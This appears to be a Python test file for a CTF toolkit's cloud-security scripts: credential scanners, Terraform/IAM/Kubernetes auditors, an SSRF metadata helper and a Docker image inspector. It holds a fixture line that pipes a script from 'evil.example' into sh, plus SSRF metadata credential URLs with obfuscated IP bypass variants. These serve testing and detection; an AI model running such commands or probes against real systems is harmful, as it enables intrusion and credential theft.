#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""test_r23_cloud_tools.py — 第 23 轮新方向 cloud（云安全）首批 8 个脚本的行为测试：
cloud_cred_leak / cloud_s3_bucket / cloud_ssrf_meta / cloud_terraform_audit / cloud_iam_policy_audit / cloud_k8s_rbac / cloud_k8s_pod_audit / cloud_docker_inspect。"""
import io
import json
import os
import subprocess
import sys
import tarfile
import tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
CLOUD = os.path.join(ROOT, "scripts", "cloud")
TMP = tempfile.mkdtemp(prefix="ctfkit-r23-cloud-")


def run(script, *args, with_json=True, timeout=60):
    cmd = [sys.executable, os.path.join(CLOUD, script)] + list(args) + (["--json"] if with_json else [])
    p = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=timeout, cwd=ROOT)
    return p.returncode, p.stdout, p.stderr


def run_json(script, *args, expect=0):
    code, out, err = run(script, *args)
    assert code == expect, (script, args, code, out[-500:], err[-300:])
    return json.loads(out)


def tmp(name):
    return os.path.join(TMP, name)


def wj(name, obj):
    p = tmp(name)
    with open(p, "w", encoding="utf-8") as f:
        json.dump(obj, f)
    return p


def test_cloud_cred_leak():
    text = "\n".join([
        "aws_access_key_id = AKIAIOSFODNN7EXAMPLE",
        "aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        '{"type": "service_account", "project_id": "x"}',
        "DefaultEndpointsProtocol=https;AccountName=acct;AccountKey=" + "A" * 44 + "==",
        "aliyun: LTAI5tQwerty12345678",
        "tencent: AKIDzABC1234567890def",
        "github: ghp_" + "a" * 36,
        "slack: xoxb-1234567890-abcdef",
        "-----BEGIN RSA PRIVATE KEY-----",
        'password = "SuperSecret123"',
    ])
    j = run_json("cloud_cred_leak.py", "--text", text)
    assert j["ok"] and j["sources"] == 1, j
    for k in ("aws_access_key", "aws_secret_key", "gcp_service_account", "azure_conn_string", "aliyun_access_key",
              "tencent_secret_id", "github_token", "slack_token", "private_key_block", "generic_secret"):
        assert j["counts"].get(k) == 1, (k, j["counts"])
    assert j["severity_counts"]["high"] == 9 and j["severity_counts"]["medium"] == 1, j["severity_counts"]
    by = {h["kind"]: h for h in j["hits"]}
    assert by["aws_access_key"]["match"] == "AKIA…MPLE" and "IOSFODNN7EXAM" not in json.dumps(j["hits"]), by["aws_access_key"]
    assert by["generic_secret"]["match"] == "password = Supe…t123", by["generic_secret"]
    assert by["azure_conn_string"]["line"] == 4 and by["github_token"]["line"] == 7, by["github_token"]
    # --grep 只看一种
    jg = run_json("cloud_cred_leak.py", "--text", text, "--grep", "aws_access_key")
    assert jg["hit_count"] == 1 and list(jg["counts"]) == ["aws_access_key"], jg["counts"]
    # --file 与 --dir
    p = tmp("leak.txt")
    open(p, "w", encoding="utf-8").write("token = \"abcdefgh1234\"\n")
    jf = run_json("cloud_cred_leak.py", "--file", p)
    assert jf["counts"].get("generic_secret") == 1, jf
    d = tmp("cred_dir")
    os.makedirs(d, exist_ok=True)
    open(os.path.join(d, "clean.txt"), "w", encoding="utf-8").write("nothing here\n")
    jc = run_json("cloud_cred_leak.py", "--dir", d)
    assert jc["hit_count"] == 0 and jc["sources"] == 1, jc
    assert run("cloud_cred_leak.py")[0] == 2
    assert run("cloud_cred_leak.py", "--file", tmp("missing.txt"))[0] == 2


def test_cloud_s3_bucket():
    j = run_json("cloud_s3_bucket.py", "--url", "s3://my-ctf-bucket/backup.zip")
    assert j["ok"] and j["bucket"] == "my-ctf-bucket" and j["key"] == "backup.zip" and j["region"] is None, j
    assert j["endpoints"]["virtual_hosted"] == "https://my-ctf-bucket.s3.amazonaws.com", j["endpoints"]
    assert j["endpoints"]["object_virtual_hosted"] == "https://my-ctf-bucket.s3.amazonaws.com/backup.zip", j["endpoints"]
    assert j["endpoints"]["path_style"] == "https://s3.amazonaws.com/my-ctf-bucket", j["endpoints"]
    keys = [c["key"] for c in j["candidate_files"]]
    assert ".env" in keys and "flag.txt" in keys and "terraform.tfstate" in keys and len(keys) == 23, len(keys)
    # 虚拟主机风格带 region
    j2 = run_json("cloud_s3_bucket.py", "--url", "https://my-bucket.s3.eu-west-1.amazonaws.com/a/b")
    assert j2["bucket"] == "my-bucket" and j2["region"] == "eu-west-1" and j2["key"] == "a/b", j2
    assert j2["endpoints"]["virtual_hosted"] == "https://my-bucket.s3.eu-west-1.amazonaws.com", j2["endpoints"]
    # 路径风格
    j3 = run_json("cloud_s3_bucket.py", "--url", "https://s3.amazonaws.com/my-bucket/x/y")
    assert j3["bucket"] == "my-bucket" and j3["key"] == "x/y" and j3["region"] is None, j3
    # website 端点
    j4 = run_json("cloud_s3_bucket.py", "--url", "http://site-bucket.s3-website-us-east-1.amazonaws.com")
    assert j4["bucket"] == "site-bucket" and j4["region"] == "us-east-1" and j4["website_endpoint"] is True, j4
    assert any("静态网站" in f for f in j4["findings"]), j4["findings"]
    # --bucket + --wordlist + --no-candidates
    j5 = run_json("cloud_s3_bucket.py", "--bucket", "bkt-1", "--region", "ap-northeast-1", "--key", "k.txt", "--wordlist", "secret.txt")
    assert j5["bucket"] == "bkt-1" and j5["endpoints"]["object_virtual_hosted"] == "https://bkt-1.s3.ap-northeast-1.amazonaws.com/k.txt", j5
    assert any(c["key"] == "secret.txt" for c in j5["candidate_files"]), j5["candidate_files"][-1]
    j6 = run_json("cloud_s3_bucket.py", "--bucket", "bkt-1", "--no-candidates")
    assert j6["candidate_files"] == [], j6
    # 错误
    assert run("cloud_s3_bucket.py", "--bucket", "Bad_Bucket")[0] == 2
    assert run("cloud_s3_bucket.py", "--bucket", "192.168.1.1")[0] == 2
    assert run("cloud_s3_bucket.py", "--url", "http://example.com/x")[0] == 2
    assert run("cloud_s3_bucket.py")[0] == 2


def test_cloud_ssrf_meta():
    j = run_json("cloud_ssrf_meta.py", "--provider", "aws")
    assert j["ok"] and j["mode"] == "targets" and j["count"] >= 8, j["count"]
    tok = [t for t in j["targets"] if t["method"] == "PUT"][0]
    assert tok["url"] == "http://169.254.169.254/latest/api/token" and tok["headers"].get("X-aws-ec2-metadata-token-ttl-seconds") == "21600", tok
    assert tok["curl"].startswith("curl -s -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'"), tok["curl"]
    assert any("iam/security-credentials" in t["url"] for t in j["targets"]), j["targets"]
    jg = run_json("cloud_ssrf_meta.py", "--provider", "gcp")
    assert jg["count"] == 4 and all(t["headers"].get("Metadata-Flavor") == "Google" for t in jg["targets"]), jg
    ja = run_json("cloud_ssrf_meta.py", "--provider", "all")
    assert ja["count"] > j["count"] + jg["count"], ja["count"]
    # URL 识别：十进制 IP 2852039166 = 169.254.169.254
    d = run_json("cloud_ssrf_meta.py", "--url", "http://2852039166/latest/meta-data/")
    assert d["ok"] and d["host_canonical"] == "169.254.169.254", d
    assert set(d["matched_providers"]) == {"aws", "azure", "digitalocean", "gcp"}, d["matched_providers"]
    for v in ("169.254.169.254", "2852039166", "0xa9fea9fe", "::ffff:169.254.169.254"):
        assert v in d["variants"], (v, d["variants"])
    assert any(e["provider"] == "azure" and e["headers"].get("Metadata") == "true" for e in d["exploits"]), d["exploits"]
    # 八进制点分 & 十六进制 & 阿里云 & 域名
    assert run_json("cloud_ssrf_meta.py", "--url", "http://0251.0376.0251.0376/")["host_canonical"] == "169.254.169.254"
    d2 = run_json("cloud_ssrf_meta.py", "--url", "http://0x646464c8/latest/meta-data/")
    assert d2["host_canonical"] == "100.100.100.200" and d2["matched_providers"] == ["aliyun"], d2
    d3 = run_json("cloud_ssrf_meta.py", "--url", "http://metadata.google.internal/computeMetadata/v1/")
    assert d3["matched_providers"] == ["gcp"], d3
    assert run("cloud_ssrf_meta.py")[0] == 2
    assert run("cloud_ssrf_meta.py", "--url", "not a url")[0] == 2


def test_cloud_terraform_audit():
    tf = tmp("main.tf")
    open(tf, "w", encoding="utf-8").write('''resource "aws_s3_bucket" "b" {
  bucket        = "x"
  acl           = "public-read"
  force_destroy = true
}
resource "aws_security_group_rule" "r" {
  cidr_blocks = ["0.0.0.0/0"]
  protocol    = "-1"
}
resource "aws_security_group" "g" {
  ingress {
    cidr_blocks = ["::/0"]
  }
  actions = ["*"]
}
resource "aws_db_instance" "db" {
  publicly_accessible = true
  storage_encrypted   = false
  skip_final_snapshot = true
  password            = "hunter2pass"
}
resource "aws_s3_bucket_versioning" "v" {
  versioning {
    enabled = false
  }
}
resource "aws_api_gateway_method" "m" {
  authorization = "NONE"
}
resource "aws_iam_role" "r" {
  assume_role_policy = <<EOF
{"Principal": "*", "Action": "*"}
EOF
}
''')
    j = run_json("cloud_terraform_audit.py", "--file", tf)
    assert j["ok"] and j["finding_count"] >= 11 and j["verdict"] == "high", j
    rules = set(j["rules_hit"])
    expect = {"s3_public_acl", "force_destroy", "open_ingress_v4", "sg_all_protocols", "open_ingress_v6", "iam_wildcard",
              "publicly_accessible", "encryption_disabled", "skip_final_snapshot", "hardcoded_secret", "versioning_disabled",
              "api_auth_none", "iam_public_policy"}
    assert expect <= rules, expect - rules
    by = {}
    for f_ in j["findings"]:
        by.setdefault(f_["rule"], []).append(f_)
    assert by["s3_public_acl"][0]["line"] == 3, by["s3_public_acl"]
    assert by["hardcoded_secret"][0]["severity"] == "high" and "密码" not in by["hardcoded_secret"][0]["message"], by["hardcoded_secret"]
    assert j["counts"]["medium"] >= 3 and j["counts"]["high"] >= 8, j["counts"]
    assert all(f_["fix"] for f_ in j["findings"]), j["findings"][0]
    # 干净目录
    d = tmp("tf_clean")
    os.makedirs(d, exist_ok=True)
    open(os.path.join(d, "ok.tf"), "w", encoding="utf-8").write('resource "x" "y" {\n  bucket = "ok"\n}\n')
    jc = run_json("cloud_terraform_audit.py", "--dir", d)
    assert jc["finding_count"] == 0 and jc["verdict"] == "clean" and jc["rules_checked"] == 14, jc
    empty = tmp("tf_empty")
    os.makedirs(empty, exist_ok=True)
    assert run("cloud_terraform_audit.py", "--dir", empty)[0] == 2
    assert run("cloud_terraform_audit.py")[0] == 2
    assert run("cloud_terraform_audit.py", "--file", tmp("missing.tf"))[0] == 2


def test_cloud_iam_policy_audit():
    p = wj("policy1.json", {"Statement": [
        {"Effect": "Allow", "Action": ["s3:GetObject"], "Resource": "arn:aws:s3:::ctf-bucket/*"},
        {"Effect": "Allow", "Action": "*", "Resource": "*"},
        {"Effect": "Deny", "Action": "iam:DeleteUser", "Resource": "*"},
    ]})
    j = run_json("cloud_iam_policy_audit.py", "--file", p, "--action", "s3:PutObject")
    assert j["ok"] and j["statement_count"] == 3, j
    assert j["counts"]["critical"] == 1 and j["counts"]["high"] == 1, j["counts"]
    rules = sorted(f_["rule"] for f_ in j["findings"])
    assert rules == ["action_wildcard", "resource_wildcard"], rules
    assert j["simulate"]["allowed"] is True and j["simulate"]["matched_statements"] == [1] and j["simulate"]["explicit_deny"] is False, j["simulate"]
    # Deny 优先
    j2 = run_json("cloud_iam_policy_audit.py", "--file", p, "--action", "iam:DeleteUser")
    assert j2["simulate"]["allowed"] is False and j2["simulate"]["explicit_deny"] is True, j2["simulate"]
    # 具体资源命中两条 Allow
    j3 = run_json("cloud_iam_policy_audit.py", "--file", p, "--action", "s3:GetObject", "--resource", "arn:aws:s3:::ctf-bucket/a.txt")
    assert j3["simulate"]["allowed"] is True and j3["simulate"]["matched_statements"] == [0, 1], j3["simulate"]
    # PassRole 组合提权
    p2 = wj("policy2.json", {"Statement": [{"Effect": "Allow", "Action": ["iam:PassRole", "ec2:RunInstances"], "Resource": "*"}]})
    jp = run_json("cloud_iam_policy_audit.py", "--file", p2)
    assert any(f_["rule"] == "passrole_chain" and f_["severity"] == "high" for f_ in jp["findings"]), jp["findings"]
    assert any(f_["rule"] == "resource_wildcard" for f_ in jp["findings"]), jp["findings"]
    # 无条件 AssumeRole vs 有条件；NotAction；权限提升动作
    p3 = wj("policy3.json", [{"Effect": "Allow", "Action": "sts:AssumeRole", "Resource": "*"},
                             {"Effect": "Allow", "Action": "iam:CreatePolicyVersion", "Resource": "*", "Condition": {"Bool": {"aws:MultiFactorAuthPresent": "true"}}}])
    j3b = run_json("cloud_iam_policy_audit.py", "--file", p3)
    assert sum(1 for f_ in j3b["findings"] if f_["rule"] == "assume_role_unconditional") == 1, j3b["findings"]
    assert any(f_["rule"] == "privilege_actions" for f_ in j3b["findings"]), j3b["findings"]
    p4 = wj("policy4.json", {"Statement": {"Effect": "Allow", "NotAction": "iam:*", "Resource": "*"}})
    j4 = run_json("cloud_iam_policy_audit.py", "--file", p4)
    assert any(f_["rule"] == "not_action" for f_ in j4["findings"]), j4["findings"]
    # 错误
    bad = tmp("bad.json")
    open(bad, "w", encoding="utf-8").write("{not json")
    assert run("cloud_iam_policy_audit.py", "--file", bad)[0] == 2
    p5 = wj("policy5.json", {"foo": 1})
    assert run("cloud_iam_policy_audit.py", "--file", p5)[0] == 2
    assert run("cloud_iam_policy_audit.py", "--file", tmp("missing.json"))[0] == 2


def test_cloud_k8s_rbac():
    doc = {"kind": "List", "items": [
        {"kind": "ClusterRole", "metadata": {"name": "secret-reader"},
         "rules": [{"apiGroups": [""], "resources": ["secrets"], "verbs": ["get", "list"]}]},
        {"kind": "ClusterRole", "metadata": {"name": "super"},
         "rules": [{"apiGroups": ["*"], "resources": ["*"], "verbs": ["*"]}]},
        {"kind": "ClusterRoleBinding", "metadata": {"name": "crb-1"},
         "roleRef": {"kind": "ClusterRole", "name": "secret-reader"},
         "subjects": [{"kind": "ServiceAccount", "name": "app", "namespace": "default"}]},
        {"kind": "RoleBinding", "metadata": {"name": "rb-anon", "namespace": "default"},
         "roleRef": {"kind": "ClusterRole", "name": "super"},
         "subjects": [{"kind": "Group", "name": "system:authenticated"}]},
    ]}
    p = wj("rbac.json", doc)
    j = run_json("cloud_k8s_rbac.py", "--file", p, "--subject", "system:serviceaccount:default:app", "--verb", "get", "--resource", "secrets")
    assert j["ok"] and j["role_count"] == 2 and j["binding_count"] == 2, j
    assert j["check"]["allowed"] is True and j["check"]["via"] == ["crb-1"], j["check"]
    rules = sorted(f_["rule"] for f_ in j["findings"])
    assert "secrets_read" in rules and "wildcard_verbs" in rules and "wildcard_resources" in rules and "broad_group" in rules, rules
    assert j["counts"]["critical"] >= 1 and j["counts"]["high"] >= 3, j["counts"]
    by = {b["binding"]: b for b in j["bindings"]}
    assert by["crb-1"]["subjects"] == ["system:serviceaccount:default:app"] and by["crb-1"]["rule_count"] == 1, by["crb-1"]
    assert "wildcard_verbs" in [r["rule"] for r in by["rb-anon"]["risks"]], by["rb-anon"]
    # 未授权的查询
    j2 = run_json("cloud_k8s_rbac.py", "--file", p, "--subject", "system:serviceaccount:default:app", "--verb", "create", "--resource", "secrets")
    assert j2["check"]["allowed"] is False and j2["check"]["via"] == [], j2["check"]
    # 通配角色允许任意
    j3 = run_json("cloud_k8s_rbac.py", "--file", p, "--subject", "system:authenticated", "--verb", "delete", "--resource", "pods")
    assert j3["check"]["allowed"] is True and j3["check"]["via"] == ["rb-anon"], j3["check"]
    # 单个对象 + pods/exec + cluster-admin
    doc2 = {"kind": "ClusterRoleBinding", "metadata": {"name": "ca"},
            "roleRef": {"kind": "ClusterRole", "name": "cluster-admin"},
            "subjects": [{"kind": "User", "name": "bob"}]}
    j4 = run_json("cloud_k8s_rbac.py", "--file", wj("rbac2.json", doc2))
    assert any(f_["rule"] == "cluster_admin" and f_["severity"] == "critical" for f_ in j4["findings"]), j4["findings"]
    assert j4["bindings"][0]["role"] == "ClusterRole/cluster-admin", j4["bindings"]
    bad = tmp("rbac_bad.json")
    open(bad, "w", encoding="utf-8").write("[]x")
    assert run("cloud_k8s_rbac.py", "--file", bad)[0] == 2
    assert run("cloud_k8s_rbac.py", "--file", wj("rbac_none.json", {"a": 1}))[0] == 2
    assert run("cloud_k8s_rbac.py", "--file", tmp("missing.json"))[0] == 2


def test_cloud_k8s_pod_audit():
    dep = {"kind": "Deployment", "metadata": {"name": "web"}, "spec": {"template": {"spec": {
        "hostNetwork": True,
        "volumes": [{"name": "sock", "hostPath": {"path": "/var/run/docker.sock"}}],
        "containers": [{"name": "app", "image": "nginx:latest",
                        "securityContext": {"privileged": True, "runAsUser": 0, "allowPrivilegeEscalation": True,
                                            "capabilities": {"add": ["SYS_ADMIN", "NET_BIND_SERVICE"]}},
                        "env": [{"name": "API_TOKEN", "value": "supersecret123"}, {"name": "MODE", "value": "prod"}]}],
        "initContainers": [{"name": "init", "image": "busybox:1.36",
                            "securityContext": {"readOnlyRootFilesystem": True, "seccompProfile": {"type": "RuntimeDefault"}}}]}}}}
    p = wj("dep.json", dep)
    j = run_json("cloud_k8s_pod_audit.py", "--file", p)
    assert j["ok"] and j["workload_count"] == 1 and j["workloads"] == ["web"], j
    assert j["counts"] == {"critical": 2, "high": 2, "medium": 3, "low": 3}, j["counts"]
    assert j["verdict"] == "critical", j["verdict"]
    rules = {f_["rule"] for f_ in j["findings"]}
    assert {"hostNetwork", "hostPath", "privileged", "capabilities", "run_as_root", "allow_privilege_escalation",
            "plaintext_env", "image_latest", "rw_rootfs", "no_seccomp"} <= rules, rules
    pe = [f_ for f_ in j["findings"] if f_["rule"] == "plaintext_env"][0]
    assert "API_TOKEN" in pe["detail"] and "supersecret123" not in pe["detail"], pe
    assert not any(f_["container"] == "init" for f_ in j["findings"]), [f_ for f_ in j["findings"] if f_["container"] == "init"]
    # 干净 Pod
    clean = {"kind": "Pod", "metadata": {"name": "ok"}, "spec": {"containers": [{"name": "c", "image": "nginx:1.25",
             "securityContext": {"readOnlyRootFilesystem": True, "seccompProfile": {"type": "RuntimeDefault"},
                                 "allowPrivilegeEscalation": False, "runAsNonRoot": True}}]}}
    jc = run_json("cloud_k8s_pod_audit.py", "--file", wj("clean.json", clean))
    assert jc["finding_count"] == 0 and jc["verdict"] == "clean", jc
    # List
    jl = run_json("cloud_k8s_pod_audit.py", "--file", wj("list.json", {"kind": "List", "items": [clean, dep]}))
    assert jl["workload_count"] == 2 and jl["counts"]["critical"] == 2, jl["counts"]
    bad = tmp("pod_bad.json")
    open(bad, "w", encoding="utf-8").write("{{")
    assert run("cloud_k8s_pod_audit.py", "--file", bad)[0] == 2
    assert run("cloud_k8s_pod_audit.py", "--file", tmp("missing.json"))[0] == 2


def make_tar(path, files):
    with tarfile.open(path, "w") as tf:
        for name, data in files.items():
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
    return path


def test_cloud_docker_inspect():
    cfg = {"config": {"Env": ["PATH=/usr/bin", "API_TOKEN=supersecret123", "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE"],
                      "Cmd": ["/bin/sh"], "User": "root"},
           "history": [{"created_by": "RUN curl http://evil.example/x.sh | sh"}, {"created_by": "CMD /bin/sh"}]}
    man = [{"Config": "blobs/config.json", "RepoTags": ["ctf/app:1.0"], "Layers": ["layer0/layer.tar", "layer1/layer.tar"]}]
    p = make_tar(tmp("image.tar"), {"manifest.json": json.dumps(man).encode(), "blobs/config.json": json.dumps(cfg).encode(),
                                    "layer0/layer.tar": b"\x00" * 100, "layer1/layer.tar": b"\x00" * 250})
    j = run_json("cloud_docker_inspect.py", "--file", p)
    assert j["ok"] and j["format"] == "docker-save" and j["repo_tags"] == ["ctf/app:1.0"], j
    assert j["layer_count"] == 2 and j["total_layer_size"] == 350, j
    assert j["cmd"] == ["/bin/sh"] and j["user"] == "root", j
    rules = sorted(f_["rule"] for f_ in j["findings"])
    assert rules == ["history_suspicious", "sensitive_env", "sensitive_env", "user_root"], rules
    assert j["counts"] == {"high": 2, "medium": 2}, j["counts"]
    assert {e["name"] for e in j["sensitive_env"]} == {"API_TOKEN", "AWS_ACCESS_KEY_ID"}, j["sensitive_env"]
    assert any(f_["severity"] == "high" and "AWS_ACCESS_KEY_ID" in f_["detail"] for f_ in j["findings"]), j["findings"]
    # 干净的 docker-save
    cfg2 = {"config": {"Env": ["PATH=/usr/bin"], "User": "1000"}, "history": [{"created_by": "RUN apk add curl"}]}
    man2 = [{"Config": "c.json", "RepoTags": ["clean:1"], "Layers": ["l0/layer.tar"]}]
    p2 = make_tar(tmp("clean.tar"), {"manifest.json": json.dumps(man2).encode(), "c.json": json.dumps(cfg2).encode(), "l0/layer.tar": b"x" * 10})
    j2 = run_json("cloud_docker_inspect.py", "--file", p2)
    assert j2["finding_count"] == 0 and j2["user"] == "1000" and j2["layer_count"] == 1, j2
    # OCI layout
    a = "aa" * 32; b = "bb" * 32; c = "cc" * 32
    idx = {"manifests": [{"digest": "sha256:" + a, "annotations": {"org.opencontainers.image.ref.name": "ctf/oci:2"}}]}
    mf = {"config": {"digest": "sha256:" + b}, "layers": [{"digest": "sha256:" + c, "size": 123}]}
    cfgb = {"config": {"Env": ["SECRET_KEY=flag{docker_env}"], "User": "nonroot"}, "history": []}
    p3 = make_tar(tmp("oci.tar"), {"index.json": json.dumps(idx).encode(), "blobs/sha256/" + a: json.dumps(mf).encode(),
                                   "blobs/sha256/" + b: json.dumps(cfgb).encode(), "blobs/sha256/" + c: b"\x00" * 123})
    j3 = run_json("cloud_docker_inspect.py", "--file", p3)
    assert j3["ok"] and j3["format"] == "oci" and j3["repo_tags"] == ["ctf/oci:2"] and j3["layer_count"] == 1 and j3["total_layer_size"] == 123, j3
    assert any(f_["rule"] == "sensitive_env" and f_["severity"] == "high" for f_ in j3["findings"]), j3["findings"]
    assert not any(f_["rule"] == "user_root" for f_ in j3["findings"]), j3["findings"]
    # 错误
    p4 = make_tar(tmp("nomani.tar"), {"a.txt": b"x"})
    assert run("cloud_docker_inspect.py", "--file", p4)[0] == 2
    notar = tmp("notar.tar")
    open(notar, "wb").write(b"not a tar")
    assert run("cloud_docker_inspect.py", "--file", notar)[0] == 2
    assert run("cloud_docker_inspect.py", "--file", tmp("missing.tar"))[0] == 2


def test_r23_cloud_help():
    for s in ("cloud_cred_leak", "cloud_s3_bucket", "cloud_ssrf_meta", "cloud_terraform_audit",
              "cloud_iam_policy_audit", "cloud_k8s_rbac", "cloud_k8s_pod_audit", "cloud_docker_inspect"):
        code, out, err = run("%s.py" % s, "--help", with_json=False)
        assert code == 0 and "usage" in out.lower() and "--json" in out, (s, code, err[:200])


def main():
    tests = [(k, v) for k, v in sorted(globals().items()) if k.startswith("test_") and callable(v)]
    passed, failed = 0, []
    for name, fn in tests:
        try:
            fn(); passed += 1; print("PASS  %s" % name)
        except Exception as e:
            failed.append((name, e)); print("FAIL  %s\n      %s: %s" % (name, type(e).__name__, e))
    print("\n%d passed, %d failed / %d total" % (passed, len(failed), len(tests)))
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())